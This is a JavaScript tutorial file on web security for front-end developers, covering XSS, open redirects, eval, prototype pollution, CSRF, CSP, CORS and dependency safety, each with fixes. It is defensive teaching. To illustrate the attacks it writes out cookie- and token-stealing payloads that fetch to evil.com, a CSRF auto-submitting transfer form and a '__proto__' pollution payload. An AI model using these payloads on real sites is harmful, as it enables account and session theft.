/*
 * ╔═══════════════════════════════════════════════════════════════════════════╗
 * ║                  WEB SECURITY FOR JAVASCRIPT DEVELOPERS                   ║
 * ╚═══════════════════════════════════════════════════════════════════════════╝
 *
 * WHY SHOULD A JS DEVELOPER CARE?
 * ─────────────────────────────────────────────────────────────────────────────
 *  • JS runs in the user's browser with access to cookies, storage, DOM and
 *    the network. A single unsafe line can leak accounts or data.
 *  • Golden rule:  NEVER TRUST USER INPUT  (forms, URLs, APIs, storage).
 *
 *
 * TOP THREATS
 * ─────────────────────────────────────────────────────────────────────────────
 *  ┌─────────────────────┬──────────────────────────────┬─────────────────────┐
 *  │ Attack              │ What happens                 │ Main defence        │
 *  ├─────────────────────┼──────────────────────────────┼─────────────────────┤
 *  │ XSS (Cross-Site     │ attacker's script runs on    │ textContent, escape,│
 *  │ Scripting)          │ YOUR page                    │ sanitize, CSP       │
 *  │ CSRF (Cross-Site    │ another site makes the user's│ SameSite cookies,   │
 *  │ Request Forgery)    │ browser send a request       │ CSRF tokens         │
 *  │ Prototype pollution │ attacker adds props to       │ validate keys,      │
 *  │                     │ Object.prototype             │ Object.create(null) │
 *  │ Code injection      │ eval / new Function / setTim-│ never eval input    │
 *  │                     │ eout("string") run input     │                     │
 *  │ Clickjacking        │ your page in hidden iframe   │ frame-ancestors CSP │
 *  │ Open redirect       │ ?next=https://evil.com       │ allow-list URLs     │
 *  │ Token theft         │ XSS reads localStorage       │ HttpOnly cookies    │
 *  │ Supply-chain        │ malicious npm package        │ audit, lockfiles    │
 *  └─────────────────────┴──────────────────────────────┴─────────────────────┘
 *
 *
 * XSS TYPES
 * ─────────────────────────────────────────────────────────────────────────────
 *   Stored     → malicious script saved in DB (comment) → shown to everyone
 *   Reflected  → script in URL/query echoed back in the page
 *   DOM-based  → client JS puts untrusted data into innerHTML / eval / href
 *
 *   ✘ DANGEROUS SINKS: innerHTML, outerHTML, insertAdjacentHTML,
 *     document.write, eval, new Function, setTimeout("code"),
 *     element.setAttribute("onclick", ...), a.href = "javascript:..."
 *
 * ═════════════════════════════════════════════════════════════════════════════
 */


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 1: XSS — why innerHTML with user input is dangerous
// ─────────────────────────────────────────────────────────────────────────────
{
    const comment =
        `<img src=x onerror="fetch('https://evil.com?c='+document.cookie)">`;

    // ✘ element.innerHTML = comment;   → the onerror code RUNS in the browser
    // ✔ element.textContent = comment; → shown as harmless text

    // ✔ Escape HTML when you must build HTML strings
    const escapeHTML = (s) =>
        String(s).replace(/[&<>"']/g, (c) => ({
            "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;",
        })[c]);
    console.log(escapeHTML(comment).slice(0, 30));
    // → "&lt;img src=x onerror=&quot;fe"
    console.log(escapeHTML("Tom & Jerry"));        // "Tom &amp; Jerry"

    // ✔ For rich HTML (e.g. markdown output) use a sanitizer library:
    //    element.innerHTML = DOMPurify.sanitize(dirtyHtml);
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 2: Dangerous URLs — javascript: links & open redirects
// ─────────────────────────────────────────────────────────────────────────────
{
    // ✘ link.href = userInput;  if userInput = "javascript:alert(1)" → XSS
    const isSafeUrl = (value) => {
        try {
            const url = new URL(value, "https://myapp.com");
            return ["http:", "https:", "mailto:"].includes(url.protocol);
        } catch {
            return false;
        }
    };
    console.log(isSafeUrl("https://example.com"));  // true
    console.log(isSafeUrl("javascript:alert(1)"));  // false
    console.log(isSafeUrl("/profile"));             // true  ← relative is fine

    // Open redirect: only allow your own domain after login
    const safeRedirect = (next) => {
        const url = new URL(next, "https://myapp.com");
        return url.origin === "https://myapp.com" ? url.pathname : "/";
    };
    console.log(safeRedirect("/dashboard"));            // "/dashboard"
    console.log(safeRedirect("https://evil.com/steal")); // "/"
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 3: eval & friends — code injection
// ─────────────────────────────────────────────────────────────────────────────
{
    const userFormula = "2 + 3";
    // ✘ eval(userFormula)  → also runs "fetch('evil.com?'+localStorage.token)"
    // ✘ new Function("return " + userFormula)()
    // ✘ setTimeout("doSomething()", 100)   ← string form is eval in disguise

    // ✔ Parse JSON with JSON.parse, never eval
    console.log(JSON.parse('{"ok":true}').ok);      // true

    // ✔ Write a tiny safe parser for what you actually need
    const safeAdd = (expr) => {
        if (!/^\s*\d+\s*\+\s*\d+\s*$/.test(expr)) {
            throw new Error("Invalid formula");
        }
        const [a, b] = expr.split("+").map(Number);
        return a + b;
    };
    console.log(safeAdd(userFormula));              // 5
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 4: Prototype pollution ★ (JavaScript-specific!)
// ─────────────────────────────────────────────────────────────────────────────
/*
 *  A naive deep-merge of user JSON can write to Object.prototype through
 *  the "__proto__" key → EVERY object in the app gets the new property.
 */
{
    function unsafeMerge(target, source) {
        for (const key in source) {
            if (typeof source[key] === "object" && source[key] !== null) {
                target[key] ??= {};
                unsafeMerge(target[key], source[key]);
            } else {
                target[key] = source[key];
            }
        }
        return target;
    }
    const attackerJSON = JSON.parse('{"__proto__": {"isAdmin": true}}');
    unsafeMerge({}, attackerJSON);
    console.log({}.isAdmin);  // true  ← every object is "admin"! 😱
    delete Object.prototype.isAdmin;                // clean up the damage

    // ✔ Fix 1: block dangerous keys
    const BLOCKED = new Set(["__proto__", "constructor", "prototype"]);
    function safeMerge(target, source) {
        for (const key of Object.keys(source)) {
            if (BLOCKED.has(key)) continue;
            const val = source[key];
            if (val && typeof val === "object") {
                if (!Object.hasOwn(target, key)) target[key] = {};
                safeMerge(target[key], val);
            } else {
                target[key] = val;
            }
        }
        return target;
    }
    safeMerge({}, attackerJSON);
    console.log({}.isAdmin);                        // undefined  ← fixed ✔

    // ✔ Fix 2: objects without a prototype for key-value data
    const dict = Object.create(null);
    dict["__proto__"] = "just a normal key";
    console.log(Object.keys(dict));                 // ["__proto__"]

    // ✔ Fix 3: use Map for user-controlled keys
    // ✔ Fix 4: Object.freeze(Object.prototype) in sensitive apps
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 5: CSRF — and how SameSite cookies stop it
// ─────────────────────────────────────────────────────────────────────────────
/*
 *   You're logged in to bank.com (session cookie stored).
 *   You visit evil.com which contains:
 *
 *     <form action="https://bank.com/transfer" method="POST">
 *       <input name="to" value="attacker"><input name="amount" value="50000">
 *     </form>
 *     <script>document.forms[0].submit()</script>
 *
 *   Browser sends bank.com cookie automatically → transfer happens! 💸
 *
 *   DEFENCES
 *    ✔ Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax (or Strict)
 *    ✔ CSRF token: random value in form/header that evil.com can't read
 *    ✔ Check Origin / Referer headers on the server
 *    ✔ Require re-authentication for sensitive actions
 */
{
    // Generating an unguessable token (browser & Node)
    const token = globalThis.crypto.randomUUID();
    console.log(/^[0-9a-f-]{36}$/.test(token));     // true
    // ✘ Never use Math.random() for tokens — it's predictable
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 6: Content Security Policy (CSP) — last line of defence
// ─────────────────────────────────────────────────────────────────────────────
/*
 *  An HTTP header that tells the browser which sources are allowed.
 *  Even if XSS slips in, inline/foreign scripts are blocked.
 */
{
    const csp = [
        "default-src 'self'",                      // only own origin by default
        "script-src 'self' https://cdn.jsdelivr.net",
        "style-src 'self' 'unsafe-inline'",
        "img-src 'self' data: https:",
        "connect-src 'self' https://api.myapp.com", // fetch / WebSocket targets
        "frame-ancestors 'none'",                  // blocks clickjacking
        "object-src 'none'",
    ].join("; ");
    console.log(csp.split("; ").length);           // 7
    // Express:  res.setHeader("Content-Security-Policy", csp);
    // Other useful headers: Strict-Transport-Security, X-Content-Type-Options:
    // nosniff, Referrer-Policy. (The `helmet` package sets them in Express.)
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 7: CORS — what it is (and what it is NOT)
// ─────────────────────────────────────────────────────────────────────────────
/*
 *   Browser at https://app.com → fetch("https://api.other.com/data")
 *   Browser asks the API: "Do you allow app.com?"
 *   API must reply with:  Access-Control-Allow-Origin: https://app.com
 *
 *   • CORS RELAXES the Same-Origin Policy — it is NOT a protection for the
 *     server. Tools like curl ignore CORS completely.
 *   • Non-simple requests (PUT, JSON body, custom headers) trigger a
 *     "preflight" OPTIONS request first.
 *   • ✘ Never reply  Access-Control-Allow-Origin: *  together with
 *     credentials (cookies) for private data.
 */


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 8: Storing secrets & tokens
// ─────────────────────────────────────────────────────────────────────────────
/*
 *   ✘ API keys / secrets in frontend code → anyone can read them (DevTools,
 *     view-source, bundled JS). Keep them on the server.
 *   ✘ Auth tokens in localStorage → any XSS can steal them.
 *   ✔ HttpOnly + Secure + SameSite cookies for sessions.
 *   ✔ Validate EVERYTHING again on the server — client checks are UX only.
 *   ✔ Use HTTPS everywhere.
 */
{
    // Constant-time comparison idea (avoid timing leaks when comparing secrets)
    const safeEqual = (a, b) => {
        if (a.length !== b.length) return false;
        let diff = 0;
        for (let i = 0; i < a.length; i++) {
            diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
        }
        return diff === 0;
    };
    console.log(safeEqual("token123", "token123")); // true
    console.log(safeEqual("token123", "token124")); // false
}


// ─────────────────────────────────────────────────────────────────────────────
// 📌 EXAMPLE 9: Dependency (supply-chain) safety
// ─────────────────────────────────────────────────────────────────────────────
/*
 *   npm audit                 → list known vulnerabilities
 *   npm audit fix             → upgrade to patched versions
 *   commit package-lock.json  → everyone installs the SAME versions
 *   npm ci                    → clean, exact install in CI
 *   ✔ Check package popularity/maintenance before installing
 *   ✔ Watch for typo-squatting names (e.g. "expresss")
 *   ✔ Use Subresource Integrity for CDN scripts:
 *     <script src="https://cdn/x.js" integrity="sha384-..." crossorigin>
 */


/*
 * ═════════════════════════════════════════════════════════════════════════════
 *  ⚡ IMPORTANT POINTS TO REMEMBER
 * ─────────────────────────────────────────────────────────────────────────────
 *  1. Never trust user input — validate on the client for UX, on the server
 *     for security.
 *  2. Use textContent; escape or sanitize before innerHTML.
 *  3. Never eval / new Function / setTimeout(string) with untrusted data.
 *  4. Allow-list URL protocols; block javascript: links & open redirects.
 *  5. Block "__proto__" / "constructor" keys when merging user objects.
 *  6. Use HttpOnly, Secure, SameSite cookies + CSRF tokens.
 *  7. Add a strict Content-Security-Policy.
 *  8. CORS is configured on the server and does not protect the server.
 *  9. Keep secrets out of frontend code; audit dependencies.
 *
 * ═════════════════════════════════════════════════════════════════════════════
 *  🎯 INTERVIEW QUESTIONS
 * ─────────────────────────────────────────────────────────────────────────────
 *  Q1. What is XSS and how do you prevent it?
 *   →  Injected scripts running in your page. Prevent with textContent,
 *      output escaping, sanitizing HTML (DOMPurify), and CSP.
 *
 *  Q2. What is CSRF and how do you prevent it?
 *   →  A forged request using the victim's cookies from another site.
 *      Prevent with SameSite cookies, CSRF tokens, Origin checks.
 *
 *  Q3. XSS vs CSRF?
 *   →  XSS runs attacker code in your site; CSRF makes the browser send
 *      unwanted requests to your site without running code there.
 *
 *  Q4. What is prototype pollution?
 *   →  Writing properties to Object.prototype via keys like "__proto__",
 *      affecting all objects. Prevent by validating keys, using Map or
 *      Object.create(null).
 *
 *  Q5. Why is eval dangerous?
 *   →  It executes arbitrary strings as code with full page privileges;
 *      also slow and blocks optimisations.
 *
 *  Q6. Where should you store JWTs?
 *   →  Preferably HttpOnly Secure SameSite cookies; localStorage is
 *      readable by any XSS.
 *
 *  Q7. What is CSP?
 *   →  An HTTP header that restricts allowed sources for scripts, styles,
 *      images, frames, etc., limiting the impact of XSS.
 *
 * ═════════════════════════════════════════════════════════════════════════════
 */
